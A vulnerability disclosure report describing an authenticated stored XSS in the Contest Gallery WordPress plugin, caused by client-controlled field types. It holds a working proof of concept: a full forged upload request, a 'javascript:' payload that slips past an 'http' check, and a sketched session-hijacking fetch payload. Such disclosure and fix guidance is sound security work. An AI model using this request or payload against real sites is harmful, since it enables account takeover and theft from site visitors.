# Contest Gallery <= 35.0.1 — Authenticated (Subscriber+) Stored XSS via Upload Field-Type Confusion

**CVE:** Pending (submitted to Patchstack VDP)
**Plugin:** [Contest Gallery](https://wordpress.org/plugins/contest-gallery/) (~900 active installs)
**Affected versions:** 30.0.6 – 35.0.1 (verified by version diffing)
**CVSS 3.1:** 5.2 (Medium) — `AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N`
**Minimum role:** Subscriber (default config); Unauthenticated if `RegUserUploadOnly=0`
**Type:** CWE-79 — Stored Cross-Site Scripting

---

## Summary

The frontend upload handler (`users-upload-check.php`) stores form-field entries using the field **type and field ID supplied by the client**, without validating them against the gallery's form-field definitions. An attacker stores an entry with `Field_Type='url-f'` for a field that is actually a plain text field. The gallery-grid JavaScript renderer (`setInfoGalleryDiv` in `cg_gallery.min.js`) treats `url-f` content as a URL and wraps it in `<a href="...">`, checking only `indexOf("http")`. A `javascript:` URI containing `http` inside a `//` comment defeats that check, producing a clickable `javascript:` link that executes in the site origin when a visitor clicks the entry title after any JS re-render (e.g. using the gallery search box).

## Root Cause (3 chained defects)

1. **No server-side field-type validation on upload** — `v10/v10-frontend/user_upload/users-upload-check.php` (~line 1265): `$ft = $value` and `$f_input_id = absint($value)` are taken directly from `$_POST['form_input']`. The registration flow DOES validate types (`functions/general/cg-user-functions.php:156-167`); the upload flow does not.
2. **JSON output trusts the entries row** — `functions/general/json-data/cg-json-upload-form-info-data-files-new.php:136,175`: `field-type` and `field-content` come straight from `wp_contest_gal1ery_entries` with no `esc_url`/scheme validation.
3. **Weak URL handling in the JS sink** — `setInfoGalleryDiv` in `v10/v10-js-min/cg_gallery.min.js`: for `field-type == "url-f"` the only check is `field-content.indexOf("http") === -1` before prefixing `http://`. A payload like `javascript:alert(1)//http` contains `http` inside a `//` comment, so no prefix is added and the `javascript:` URI survives into the href.

## Steps to Reproduce

### Prerequisites
- WordPress with Contest Gallery 35.0.1 installed
- A gallery created with default settings (auto-creates a text field "Title" as `Field1IdGalleryView`, enables `ActivateUpload=1`)
- `[cg_users_upload id="X"]` and `[cg_gallery id="X"]` shortcodes placed on pages
- A Subscriber-level account (default `RegUserUploadOnly=1` requires login)

### 1. Extract nonce and field IDs (as Subscriber)

Open the upload page and extract from the HTML:
- `cg_nonce` from the localized `CG1LAction` object
- `check` value from hidden input `name='check' id='cg_check'`
- Title field ID from the form (default: `3`)

### 2. Submit the malicious upload

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary=----BOUNDARY
Cookie: <subscriber_session_cookies>

------BOUNDARY
Content-Disposition: form-data; name="action"

post_cg_gallery_form_upload
------BOUNDARY
Content-Disposition: form-data; name="cg_nonce"

<nonce_from_step_1>
------BOUNDARY
Content-Disposition: form-data; name="check"

<check_hash_from_step_1>
------BOUNDARY
Content-Disposition: form-data; name="GalleryID"

1
------BOUNDARY
Content-Disposition: form-data; name="cg_upload_action"

1
------BOUNDARY
Content-Disposition: form-data; name="data[0][]"; filename="test.png"
Content-Type: image/png

<valid_1x1_PNG_bytes>
------BOUNDARY
Content-Disposition: form-data; name="form_input[0][]"

url
------BOUNDARY
Content-Disposition: form-data; name="form_input[0][]"

3
------BOUNDARY
Content-Disposition: form-data; name="form_input[0][]"

2
------BOUNDARY
Content-Disposition: form-data; name="form_input[0][]"

javascript:opener.window.__cgxss=9//http
------BOUNDARY--
```

Key parameters:
- `form_input[0][]` = `url` — **claimed field type** (client-controlled, never validated)
- `form_input[0][]` = `3` — field ID of the admin's **TEXT** field (type confusion)
- `form_input[0][]` = `2` — field order
- `form_input[0][]` = `javascript:opener.window.__cgxss=9//http` — **payload**

### 3. Verify storage (optional)

The entry is stored in `wp_contest_gal1ery_entries` with `Field_Type='url-f'` and auto-activated (`ActivateUpload=1` default). The image-info JSON at `uploads/contest-gallery/gallery-id-1/json/image-info/image-info-<pid>.json` contains:

```json
{"3":{"field-type":"url-f","field-title":"Title","field-content":"javascript:opener.window.__cgxss=9\/\/http"}}
```

### 4. Trigger the XSS (as any visitor)

1. Open the gallery page (`[cg_gallery id="1"]`)
2. **Type anything in the gallery search box** — this triggers a JS re-render (`masonry.init` → `setInfo` → `setInfoGalleryView` → `setInfoGalleryDiv`)
3. The entry title now renders as:
   ```html
   <a class="cg_gallery_info_href" href="javascript:opener.window.__cgxss=9//http" target="_href">Title</a>
   ```
4. **Click the title link** — the `javascript:` URI executes. The canary `window.__cgxss` is set to `9` on the gallery page (via the `_href` named context's `opener`).

## Payload

```
javascript:opener.window.__cgxss=9//http
```

The `//http` comment defeats the `indexOf("http")` check — without it, the sink prefixes `http://` and the payload is inert. The `opener.window` reaches back to the gallery page from the `_href` named target context, executing in the site origin.

For a real-world payload (e.g. session hijacking):
```
javascript:fetch('/wp-admin/admin-ajax.php?action=...',{method:'POST',credentials:'include',body:'...'}})//http
```

## Negative Controls (verified)

| Submitted type | Payload | Result |
|---|---|---|
| `url` (confused) on text field | `javascript:opener.window.__cgxss=9//http` | `<a href="javascript:...">` — **XSS executes** |
| `nf` (honest text type) | Same payload | Plaintext `<p>` — no link, no execution |
| `url` | `javascript:...=88` (no "http") | `<a href="http://javascript:...">` — prefixed, inert |

Control 1 proves the **type confusion** arms the payload. Control 2 proves the **`//http` comment** defeats the check.

## Impact

Any visitor (including administrators) who triggers a gallery re-render (search/sort/filter) and clicks the entry title executes attacker-controlled JavaScript in the site origin: session-riding actions, admin-level actions if an admin clicks, content injection, credential phishing. Stored, persistent, triggered through normal gallery usage.

**Limitations:** Requires victim interaction (UI:R) — the victim must use search/sort/filter AND click the entry title. Initial page render shows plaintext (no link).

## Suggested Fix

1. **Validate field type/ID server-side** in `users-upload-check.php` — mirror the registration flow's validation at `cg-user-functions.php:156-167`; reject mismatches between submitted type and field definition.
2. **Scheme-validate URL content** in `cg-json-upload-form-info-data-files-new.php` — use `esc_url_raw` with allowed protocols before output.
3. **Fix the JS sink** in `setInfoGalleryDiv` — replace `indexOf("http")` with a proper URL scheme allowlist (`/^https?:\/\//i`) and build anchors with DOM APIs (`.attr('href', ...)`) instead of HTML string concatenation.

## Novelty

No public CVE covers version 35.0.1 (Patchstack DB lists 53 entries; newest fixed version is 34.0.6). Version diffing confirms the vulnerable code path (`setInfoGalleryDiv` url-f branch, `users-upload-check.php` insert-loop type handling, `cg-json-upload-form-info-data-files-new.php`) is **byte-identical** across 30.0.6–35.0.1 and was **never modified** by any of the four 2026 stored-XSS security releases (30.0.7, 34.0.2, 34.0.6 covering CVE-2026-65447, -61986, -111837, -140999, -140995).

## References

- Plugin: https://wordpress.org/plugins/contest-gallery/
- Patchstack DB: https://patchstack.com/database/Wordpress/Plugin/contest-gallery
- Vendor VDP: https://patchstack.com/database/report/wordpress/plugin/contest-gallery

---

*Discovered and reproduced: 2026-12-22. Tested on WordPress 7.2 / PHP 8.3 / MariaDB, default gallery configuration.*
